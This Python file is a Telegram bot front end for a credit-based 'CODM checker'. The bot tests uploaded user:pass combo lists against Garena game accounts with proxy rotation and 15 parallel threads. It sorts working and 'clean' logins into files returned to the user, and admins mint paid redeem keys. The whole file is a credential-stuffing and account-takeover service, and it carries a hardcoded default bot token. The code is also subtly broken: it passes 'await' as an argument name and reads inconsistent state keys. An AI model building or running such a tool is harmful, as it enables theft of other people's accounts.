#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
bot.py — Telegram front-end for the Garena CODM checker.

Install:
    pip install pyTelegramBotAPI requests pycryptodome

Setup:
    1. rename the checker script to `checker.py` (same directory as this file)
    2. export BOT_TOKEN=<your bot token>
    3. export ADMIN_USERS=<comma-separated telegram numeric IDs>
    4. python bot.py

Notes:
    - the bot and the CLI share checker.db, so credit state is unified
    - do not run CLI and bot against the same fresh_cookie.txt /
      banned_cookies.txt at the same time; SQLite is fine, plain-text
      seed files are not lock-protected
"""
from __future__ import annotations

import io
import json
import os
import sys
import time
import threading
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime
from pathlib import Path
from typing import Dict, List, Optional

try:
    import telebot
    from telebot import types
except ImportError:
    sys.exit('missing pyTelegramBotAPI — pip install pyTelegramBotAPI')

try:
    import checker as chk
except ImportError:
    sys.exit('checker.py not found — rename the checker script to checker.py')

BOT_TOKEN = os.getenv('BOT_TOKEN', '8928614424:AAHVZf7B62hVN08CW7Ky-HUhlLzaCb9BbkU').strip()
if not BOT_TOKEN:
    sys.exit('BOT_TOKEN env var missing')

bot = telebot.TeleBot(BOT_TOKEN, parse_mode='HTML', disable_web_page_preview=True)

CM  = chk.CookieManager()
PM  = chk.ProxyManager()
CREDIT_COST = chk.CREDITS_PER_CHECK

STATE_LOCK = threading.Lock()
STATE: Dict[int, dict] = {}


# ── helpers ───────────────────────────────────────────────────────────
def uid_of(m) -> str:
    return str(m.from_user.id)


def is_admin(uid: str) -> bool:
    return chk.is_admin(uid)


def get_credits(uid: str) -> int:
    row = chk.db_get_user(uid)
    return int(row['credits']) if row else 0


def esc(s) -> str:
    s = str(s)
    return s.replace('&', '&amp;').replace('<', '&lt;').replace('>', '&gt;')


def fmt_int(n) -> str:
    try:
        return f'{int(n):,}'
    except Exception:
        return '0'


def set_state(chat_id: int, **kv) -> None:
    with STATE_LOCK:
        STATE.setdefault(chat_id, {}).update(kv)


def pop_state(chat_id: int) -> dict:
    with STATE_LOCK:
        return STATE.pop(chat_id, {})


def peek_state(chat_id: int) -> dict:
    with STATE_LOCK:
        return dict(STATE.get(chat_id, {}))


def menu_markup(admin: bool) -> types.InlineKeyboardMarkup:
    mk = types.InlineKeyboardMarkup(row_width=2)
    mk.add(
        types.InlineKeyboardButton('🔍 Check', callback_data='menu:check'),
        types.InlineKeyboardButton('📦 Bulk',  callback_data='menu:bulk'),
    )
    mk.add(
        types.InlineKeyboardButton('🎟 Redeem', callback_data='menu:redeem'),
        types.InlineKeyboardButton('👤 Me',     callback_data='menu:me'),
    )
    mk.add(types.InlineKeyboardButton('❔ Help', callback_data='menu:help'))
    if admin:
        mk.add(types.InlineKeyboardButton('⚙ Admin panel', callback_data='admin:panel'))
    return mk


# ── formatting ────────────────────────────────────────────────────────
def fmt_valid_tg(account: str, info: dict, elapsed: float) -> str:
    lines = [
        '<b>✅ VALID</b>',
        f'account: <code>{esc(account)}</code>',
        f'uid:     <code>{esc(info.get("uid") or "—")}</code>',
        f'username:{esc(info.get("username") or "—")}',
        f'country: {esc(info.get("country") or "—")}',
        f'shell:   {fmt_int(info.get("shell") or 0)}',
        f'email:   <code>{esc(chk._mask_email(info.get("email") or ""))}</code>',
        f'mobile:  <code>{esc(chk._mask_phone(info.get("mobile") or ""))}</code>',
    ]
    if info.get('banned'):
        lines.append('status:  <b>BANNED</b>')
    elif info.get('is_clean'):
        lines.append('status:  <b>CLEAN</b>')
    else:
        lines.append('status:  NOT CLEAN')
    if info.get('has_codm'):
        lines.append('──── CODM ────')
        lines.append(f'level:   {info.get("codm_level") or 0}')
        lines.append(f'ign:     {esc(info.get("codm_nickname") or "—")}')
        lines.append(f'uid:     <code>{esc(info.get("codm_uid") or "—")}</code>')
        lines.append(f'region:  {esc(info.get("codm_region") or "—")}')
    else:
        lines.append('codm:    <b>not linked</b>')
    lines.append(f'<i>{elapsed:.1f}s</i>')
    return '\n'.join(lines)


def fmt_invalid_tg(account: str, reason: str, elapsed: float) -> str:
    return (
        f'<b>❌ INVALID</b>\n'
        f'account: <code>{esc(account)}</code>\n'
        f'reason:  {esc(reason)}\n'
        f'<i>{elapsed:.1f}s</i>'
    )


def fmt_error_tg(account: str, reason: str, elapsed: float) -> str:
    return (
        f'<b>⚠ ERROR</b>\n'
        f'account: <code>{esc(account)}</code>\n'
        f'reason:  {esc(reason)}\n'
        f'<i>{elapsed:.1f}s</i>'
    )


def progress_text(done: int, total: int, c: dict, rate: float) -> str:
    return (
        f'<b>📦 Bulk running</b>\n'
        f'progress: {done}/{total}\n'
        f'valid: <b>{c["valid"]}</b>   invalid: {c["invalid"]}   error: {c["error"]}\n'
        f'codm: <b>{c["codm"]}</b>   clean: <b>{c["clean"]}</b>\n'
        f'rate: {rate:.1f}/s'
    )


# ── core: single check ────────────────────────────────────────────────
def run_single(chat_id: int, msg_id: int, uid: str, account: str, password: str) -> None:
    t0 = time.time()
    try:
        res, reason, info = chk.check_one_full(account, password, CM, PM, rotate_always=False)
    except Exception as e:
        res, reason, info = 'error', f'exc_{type(e).__name__}', None
    elapsed = time.time() - t0

    chk.db_log_check(uid, account, res == 'valid', info if res == 'valid' else None)

    if res == 'valid' and info:
        text = fmt_valid_tg(account, info, elapsed)
    elif res == 'invalid':
        text = fmt_invalid_tg(account, reason, elapsed)
    else:
        text = fmt_error_tg(account, reason, elapsed)

    try:
        bot.edit_message_text(text, chat_id, msg_id)
    except Exception:
        try:
            bot.send_message(chat_id, text)
        except Exception:
            pass


def do_check(m, combo: str) -> None:
    uid = uid_of(m)
    chk.db_ensure_user(uid)
    parsed = chk._clean_line(combo)
    if not parsed:
        bot.reply_to(m, 'invalid combo — expected <code>user:pass</code>')
        return
    account, password = parsed

    if not is_admin(uid) and CREDIT_COST > 0:
        if not chk.db_take_credits(uid, CREDIT_COST):
            bot.reply_to(
                m,
                f'⛔ insufficient credits — need {fmt_int(CREDIT_COST)}, '
                f'have {fmt_int(get_credits(uid))}',
            )
            return

    msg = bot.reply_to(m, f'🔍 checking <code>{esc(account)}</code>…')
    threading.Thread(
        target=run_single,
        args=(msg.chat.id, msg.message_id, uid, account, password),
        daemon=True,
    ).start()


# ── core: bulk ────────────────────────────────────────────────────────
def run_bulk(chat_id: int, msg_id: int, uid: str, accounts: List[tuple]) -> None:
    ts = datetime.now().strftime('%Y%m%d_%H%M%S')
    out_dir = Path('Results') / f'bot_{uid}_{ts}'
    out_dir.mkdir(parents=True, exist_ok=True)

    handles = {
        'valid':        open(out_dir / 'valid.txt',         'w', encoding='utf-8', buffering=1),
        'valid_codm':   open(out_dir / 'valid_codm.txt',    'w', encoding='utf-8', buffering=1),
        'valid_clean':  open(out_dir / 'valid_clean.txt',   'w', encoding='utf-8', buffering=1),
        'valid_det':    open(out_dir / 'valid_detailed.txt','w', encoding='utf-8', buffering=1),
        'invalid':      open(out_dir / 'invalid.txt',       'w', encoding='utf-8', buffering=1),
        'error':        open(out_dir / 'errors.txt',        'w', encoding='utf-8', buffering=1),
    }

    lock = threading.Lock()
    counters = {'valid': 0, 'invalid': 0, 'error': 0, 'codm': 0, 'clean': 0}
    done = [0]
    start = time.time()
    last_edit = [0.0]
    total = len(accounts)

    def handle(item):
        account, password = item
        try:
            res, reason, info = chk.check_one_full(account, password, CM, PM, rotate_always=True)
        except Exception as e:
            res, reason, info = 'error', f'exc_{type(e).__name__}', None
        chk.db_log_check(uid, account, res == 'valid', info if res == 'valid' else None)

        with lock:
            done[0] += 1
            if res == 'valid' and info:
                handles['valid'].write(f'{account}:{password}\n')
                handles['valid_det'].write(
                    f'=== {account}:{password} ===\n{json.dumps(info, default=str)}\n\n'
                )
                counters['valid'] += 1
                if info.get('has_codm'):
                    counters['codm'] += 1
                    handles['valid_codm'].write(f'{account}:{password}\n')
                    if info.get('is_clean'):
                        counters['clean'] += 1
                        handles['valid_clean'].write(f'{account}:{password}\n')
            elif res == 'invalid':
                handles['invalid'].write(f'{account}:{password}\n')
                counters['invalid'] += 1
            else:
                handles['error'].write(f'{account}:{password}  | {reason}\n')
                counters['error'] += 1

    try:
        with ThreadPoolExecutor(max_workers=15) as ex:
            futs = [ex.submit(handle, it) for it in accounts]
            for f in as_completed(futs):
                try:
                    f.result()
                except Exception:
                    pass
                now = time.time()
                if now - last_edit[0] >= 3.0 or done[0] == total:
                    last_edit[0] = now
                    rate = done[0] / max(now - start, 0.001)
                    try:
                        bot.edit_message_text(
                            progress_text(done[0], total, counters, rate),
                            chat_id, msg_id,
                        )
                    except Exception:
                        pass
    finally:
        for fh in handles.values():
            try:
                fh.close()
            except Exception:
                pass

    elapsed = time.time() - start
    rate = done[0] / max(elapsed, 0.001)
    summary = (
        f'<b>📦 Bulk done</b>\n'
        f'processed: {done[0]}/{total}\n'
        f'valid:     <b>{counters["valid"]}</b>\n'
        f'invalid:   {counters["invalid"]}\n'
        f'error:     {counters["error"]}\n'
        f'codm:      <b>{counters["codm"]}</b>\n'
        f'clean:     <b>{counters["clean"]}</b>\n'
        f'<i>{elapsed:.1f}s · {rate:.1f}/s</i>'
    )
    try:
        bot.edit_message_text(summary, chat_id, msg_id)
    except Exception:
        try:
            bot.send_message(chat_id, summary)
        except Exception:
            pass

    for key, fname in (
        ('valid',       'valid.txt'),
        ('valid_codm',  'valid_codm.txt'),
        ('valid_clean', 'valid_clean.txt'),
        ('valid_det',   'valid_detailed.txt'),
        ('invalid',     'invalid.txt'),
        ('error',       'errors.txt'),
    ):
        p = out_dir / fname
        if not p.exists() or p.stat().st_size == 0:
            continue
        try:
            with open(p, 'rb') as f:
                bot.send_document(chat_id, f, caption=fname)
        except Exception:
            pass


# ── user commands ─────────────────────────────────────────────────────
@bot.message_handler(commands=['start'])
def cmd_start(m):
    uid = uid_of(m)
    chk.db_ensure_user(uid)
    row = chk.db_get_user(uid)
    admin = bool(row and row['is_admin'])
    bot.reply_to(
        m,
        f'<b>◈ CODM Checker</b>\n'
        f'user: <code>{esc(uid)}</code>\n'
        f'credits: <b>{fmt_int(row["credits"])}</b>'
        f'{"  ★admin" if admin else ""}\n'
        f'cost/check: {fmt_int(CREDIT_COST)}',
        reply_markup=menu_markup(admin),
    )


@bot.message_handler(commands=['help'])
def cmd_help(m):
    _help(m)


def _help(m):
    admin = is_admin(uid_of(m))
    lines = [
        '<b>◈ Commands</b>',
        '/start — menu',
        '/me — balance + stats',
        '/check user:pass — single check',
        '/bulk — upload combos file',
        '/redeem KEY — claim credits',
        '/help — this list',
        '/cancel — clear pending input',
    ]
    if admin:
        lines += [
            '',
            '<b>⚙ Admin</b>',
            '/panel — inline admin panel',
            '/gen credits [count] — mint keys',
            '/addcredits uid amount — adjust balance',
            '/revoke KEY — revoke unused key',
            '/users — list recent users',
            '/stats — global stats',
            '/broadcast text — message all users',
        ]
    bot.reply_to(m, '\n'.join(lines))


@bot.message_handler(commands=['me'])
def cmd_me(m):
    _show_me(m)


def _show_me(m):
    uid = uid_of(m)
    chk.db_ensure_user(uid)
    row = chk.db_get_user(uid)
    st = chk.db_user_stats(uid)
    admin = bool(row and row['is_admin'])
    bot.reply_to(
        m,
        f'<b>◈ {esc(uid)}</b>{"  ★" if admin else ""}\n'
        f'credits:  <b>{fmt_int(row["credits"])}</b>\n'
        f'checks:   {fmt_int(st["total"])}\n'
        f'valid:    {fmt_int(st["ok"])}\n'
        f'codm:     {fmt_int(st["codm"])}\n'
        f'clean:    {fmt_int(st["clean"])}\n'
        f'top lvl:  {st["max_lv"]}\n'
        f'cost/chk: {fmt_int(CREDIT_COST)}',
    )


@bot.message_handler(commands=['check'])
def cmd_check(m):
    parts = m.text.split(maxsplit=1)
    if len(parts) < 2:
        bot.reply_to(m, 'usage: <code>/check user:pass</code>')
        return
    do_check(m, parts[1].strip())


@bot.message_handler(commands=['bulk'])
def cmd_bulk(m):
    set_state(m.chat.id, state='bulk_file')
    bot.reply_to(m, '📦 upload a <code>.txt</code> file of <code>user:pass</code> lines')


@bot.message_handler(commands=['redeem'])
def cmd_redeem(m):
    parts = m.text.split(maxsplit=1)
    if len(parts) < 2:
        set_state(m.chat.id, await='redeem')
        bot.reply_to(m, '🎟 send your KEY')
        return
    _do_redeem(m, parts[1].strip())


def _do_redeem(m, key: str):
    uid = uid_of(m)
    chk.db_ensure_user(uid)
    got = chk.db_redeem_key(key, uid)
    if got is None:
        bot.reply_to(m, '❌ invalid, revoked, or already used')
        return
    bot.reply_to(
        m,
        f'✅ redeemed <b>{fmt_int(got)}</b> credits\n'
        f'balance: {fmt_int(get_credits(uid))}',
    )


@bot.message_handler(commands=['cancel'])
def cmd_cancel(m):
    pop_state(m.chat.id)
    bot.reply_to(m, '✔ cancelled')


# ── admin commands ────────────────────────────────────────────────────
def _admin_only(m) -> bool:
    if not is_admin(uid_of(m)):
        bot.reply_to(m, '⛔ admin only')
        return False
    return True


@bot.message_handler(commands=['panel', 'admin'])
def cmd_panel(m):
    if not _admin_only(m):
        return
    mk = types.InlineKeyboardMarkup(row_width=2)
    mk.add(
        types.InlineKeyboardButton('🔑 Gen keys',     callback_data='admin:gen'),
        types.InlineKeyboardButton('➕ Add credits',  callback_data='admin:addcr'),
    )
    mk.add(
        types.InlineKeyboardButton('👥 Users',        callback_data='admin:users'),
        types.InlineKeyboardButton('📊 Stats',        callback_data='admin:stats'),
    )
    mk.add(
        types.InlineKeyboardButton('🔒 Revoke key',   callback_data='admin:revoke'),
        types.InlineKeyboardButton('📣 Broadcast',    callback_data='admin:bc'),
    )
    bot.reply_to(m, '<b>⚙ Admin panel</b>', reply_markup=mk)


@bot.message_handler(commands=['gen'])
def cmd_gen(m):
    if not _admin_only(m):
        return
    parts = m.text.split()
    if len(parts) < 2 or not parts[1].isdigit():
        bot.reply_to(m, 'usage: <code>/gen credits [count]</code>')
        return
    credits = min(max(int(parts[1]), 1), 1_000_000)
    count = 1
    if len(parts) > 2 and parts[2].isdigit():
        count = min(max(int(parts[2]), 1), 200)

    uid = uid_of(m)
    keys: List[str] = []
    for _ in range(count):
        k = chk.gen_key()
        chk.db_create_key(k, credits, uid)
        keys.append(k)

    ts = datetime.now().strftime('%Y%m%d_%H%M%S')
    buf = io.BytesIO(('\n'.join(keys) + '\n').encode('utf-8'))
    buf.name = f'keys_{credits}x{count}_{ts}.txt'
    bot.send_document(
        m.chat.id, buf,
        caption=f'✔ {count} × {fmt_int(credits)} credits',
    )
    preview = '\n'.join(f'<code>{esc(k)}</code>' for k in keys[:5])
    if len(keys) > 5:
        preview += f'\n… +{len(keys) - 5} more'
    bot.send_message(m.chat.id, preview)


@bot.message_handler(commands=['addcredits', 'delcredits'])
def cmd_addcredits(m):
    if not _admin_only(m):
        return
    parts = m.text.split()
    if len(parts) < 3:
        bot.reply_to(m, 'usage: <code>/addcredits uid amount</code> (negative subtracts)')
        return
    target = parts[1].strip()
    try:
        amount = int(parts[2])
    except ValueError:
        bot.reply_to(m, 'amount must be an integer')
        return
    chk.db_ensure_user(target)
    chk.db_add_credits(target, amount)
    row = chk.db_get_user(target)
    bot.reply_to(m, f'✔ <code>{esc(target)}</code> → {fmt_int(row["credits"])} cr')


@bot.message_handler(commands=['revoke'])
def cmd_revoke(m):
    if not _admin_only(m):
        return
    parts = m.text.split(maxsplit=1)
    if len(parts) < 2:
        bot.reply_to(m, 'usage: <code>/revoke KEY</code>')
        return
    ok = chk.db_revoke_key(parts[1].strip())
    bot.reply_to(m, '✔ revoked' if ok else '❌ not found or already redeemed')


@bot.message_handler(commands=['users'])
def cmd_users(m):
    if not _admin_only(m):
        return
    rows = chk.db_all_users(limit=50)
    if not rows:
        bot.reply_to(m, 'no users yet')
        return
    lines = ['<b>👥 Users</b>']
    for r in rows:
        star = '★' if r['is_admin'] else '·'
        lines.append(f'{star} <code>{esc(r["user_id"])}</code> — {fmt_int(r["credits"])} cr')
    bot.reply_to(m, '\n'.join(lines))


@bot.message_handler(commands=['stats'])
def cmd_stats(m):
    if not _admin_only(m):
        return
    s = chk.db_global_stats()
    bot.reply_to(
        m,
        '<b>📊 Global stats</b>\n'
        f'users:         {fmt_int(s["users"])}\n'
        f'checks:        {fmt_int(s["total_checks"])}  (24h: {fmt_int(s["checks_24h"])})\n'
        f'codm hits:     {fmt_int(s["codm"])}\n'
        f'clean hits:    {fmt_int(s["clean"])}\n'
        f'keys total:    {fmt_int(s["keys_total"])}\n'
        f'keys live:     {fmt_int(s["keys_live"])}\n'
        f'keys used:     {fmt_int(s["keys_used"])}',
    )


@bot.message_handler(commands=['broadcast'])
def cmd_broadcast(m):
    if not _admin_only(m):
        return
    parts = m.text.split(maxsplit=1)
    if len(parts) < 2:
        bot.reply_to(m, 'usage: <code>/broadcast text</code> (HTML)')
        return
    text = parts[1]
    bot.reply_to(m, '📣 broadcasting…')
    threading.Thread(
        target=_broadcast_worker, args=(m.chat.id, text), daemon=True,
    ).start()


def _broadcast_worker(chat_id: int, text: str) -> None:
    rows = chk.db_all_users(limit=100_000)
    sent = failed = 0
    for r in rows:
        try:
            bot.send_message(int(r['user_id']), text)
            sent += 1
        except Exception:
            failed += 1
        time.sleep(0.05)
    try:
        bot.send_message(chat_id, f'✔ broadcast done — sent={sent} failed={failed}')
    except Exception:
        pass


# ── callbacks ─────────────────────────────────────────────────────────
@bot.callback_query_handler(func=lambda c: c.data and c.data.startswith('menu:'))
def cb_menu(c):
    action = c.data.split(':', 1)[1]
    try:
        bot.answer_callback_query(c.id)
    except Exception:
        pass
    chat = c.message.chat.id
    if action == 'check':
        set_state(chat, await='check')
        bot.send_message(chat, 'send <code>account:password</code>')
    elif action == 'bulk':
        set_state(chat, await='bulk_file')
        bot.send_message(chat, 'upload a <code>.txt</code> file of <code>user:pass</code> lines')
    elif action == 'redeem':
        set_state(chat, await='redeem')
        bot.send_message(chat, 'send your KEY')
    elif action == 'me':
        _show_me(c.message)
    elif action == 'help':
        _help(c.message)


@bot.callback_query_handler(func=lambda c: c.data and c.data.startswith('admin:'))
def cb_admin(c):
    if not is_admin(str(c.from_user.id)):
        try:
            bot.answer_callback_query(c.id, 'admin only')
        except Exception:
            pass
        return
    action = c.data.split(':', 1)[1]
    try:
        bot.answer_callback_query(c.id)
    except Exception:
        pass
    if action == 'panel':
        cmd_panel(c.message)
        return
    hints = {
        'gen':    'send <code>/gen credits [count]</code>',
        'addcr':  'send <code>/addcredits uid amount</code>',
        'users':  'send <code>/users</code>',
        'stats':  'send <code>/stats</code>',
        'revoke': 'send <code>/revoke KEY</code>',
        'bc':     'send <code>/broadcast text</code>',
    }
    bot.send_message(c.message.chat.id, '▸ ' + hints.get(action, ''))


@bot.callback_query_handler(func=lambda c: c.data and c.data.startswith('bulk:'))
def cb_bulk(c):
    chat = c.message.chat.id
    action = c.data.split(':', 1)[1]
    st = pop_state(chat)
    if action == 'no':
        try:
            bot.answer_callback_query(c.id, 'cancelled')
        except Exception:
            pass
        try:
            bot.edit_message_reply_markup(chat, c.message.message_id, reply_markup=None)
        except Exception:
            pass
        return

    accounts = st.get('accounts') or []
    if not accounts:
        try:
            bot.answer_callback_query(c.id, 'session expired')
        except Exception:
            pass
        return

    uid = str(c.from_user.id)
    cost = int(st.get('cost') or 0)
    if cost and not chk.db_take_credits(uid, cost):
        try:
            bot.answer_callback_query(c.id, 'insufficient credits')
        except Exception:
            pass
        return

    try:
        bot.answer_callback_query(c.id, 'started')
    except Exception:
        pass
    try:
        bot.edit_message_text(
            progress_text(0, len(accounts),
                          {'valid': 0, 'invalid': 0, 'error': 0, 'codm': 0, 'clean': 0},
                          0.0),
            chat, c.message.message_id,
        )
    except Exception:
        pass
    threading.Thread(
        target=run_bulk,
        args=(chat, c.message.message_id, uid, accounts),
        daemon=True,
    ).start()


# ── documents (bulk upload) ───────────────────────────────────────────
@bot.message_handler(content_types=['document'])
def on_document(m):
    st = peek_state(m.chat.id)
    if st.get('await') != 'bulk_file':
        bot.reply_to(m, 'send /bulk first, then upload a .txt file')
        return

    doc = m.document
    fname = (doc.file_name or '').lower()
    if not fname.endswith('.txt'):
        bot.reply_to(m, 'only <code>.txt</code> files')
        return

    try:
        fi = bot.get_file(doc.file_id)
        data = bot.download_file(fi.file_path)
    except Exception as e:
        bot.reply_to(m, f'download failed: {esc(e)}')
        return

    accounts = [t for line in data.decode('utf-8', errors='ignore').splitlines()
                if (t := chk._clean_line(line))]
    if not accounts:
        bot.reply_to(m, 'no valid <code>user:pass</code> lines')
        return

    uid = uid_of(m)
    chk.db_ensure_user(uid)
    admin = is_admin(uid)
    cost = 0 if admin else len(accounts) * CREDIT_COST
    have = get_credits(uid)
    if not admin and cost > have:
        bot.reply_to(
            m,
            f'⛔ insufficient credits — need {fmt_int(cost)}, have {fmt_int(have)}',
        )
        return

    set_state(m.chat.id, await=None, accounts=accounts, cost=cost)
    mk = types.InlineKeyboardMarkup(row_width=2)
    mk.add(
        types.InlineKeyboardButton(f'✔ Start  ({fmt_int(cost)} cr)', callback_data='bulk:go'),
        types.InlineKeyboardButton('✖ Cancel', callback_data='bulk:no'),
    )
    bot.reply_to(
        m,
        f'<b>📦 Bulk ready</b>\n'
        f'accounts: {fmt_int(len(accounts))}\n'
        f'cost:     {fmt_int(cost)} cr\n'
        f'balance:  {fmt_int(have)} cr',
        reply_markup=mk,
    )


# ── text fallback (routes pending state) ──────────────────────────────
@bot.message_handler(func=lambda m: True, content_types=['text'])
def on_text(m):
    if m.text.startswith('/'):
        return
    st = peek_state(m.chat.id)
    aw = st.get('await')
    if aw == 'check':
        pop_state(m.chat.id)
        do_check(m, m.text.strip())
        return
    if aw == 'redeem':
        pop_state(m.chat.id)
        _do_redeem(m, m.text.strip())
        return
    bot.reply_to(m, 'send /help for commands')


# ── entrypoint ────────────────────────────────────────────────────────
def _main() -> None:
    chk.init_db()
    print('◈ klen-bot booting')
    print(f'  admins:      {sorted(chk.ADMIN_USERS)}')
    print(f'  pool:        {CM.size()} seeds')
    print(f'  proxies:     {PM.size()}')
    print(f'  cost/check:  {CREDIT_COST}')
    bot.infinity_polling(skip_pending=True, timeout=30)


if __name__ == '__main__':
    _main()
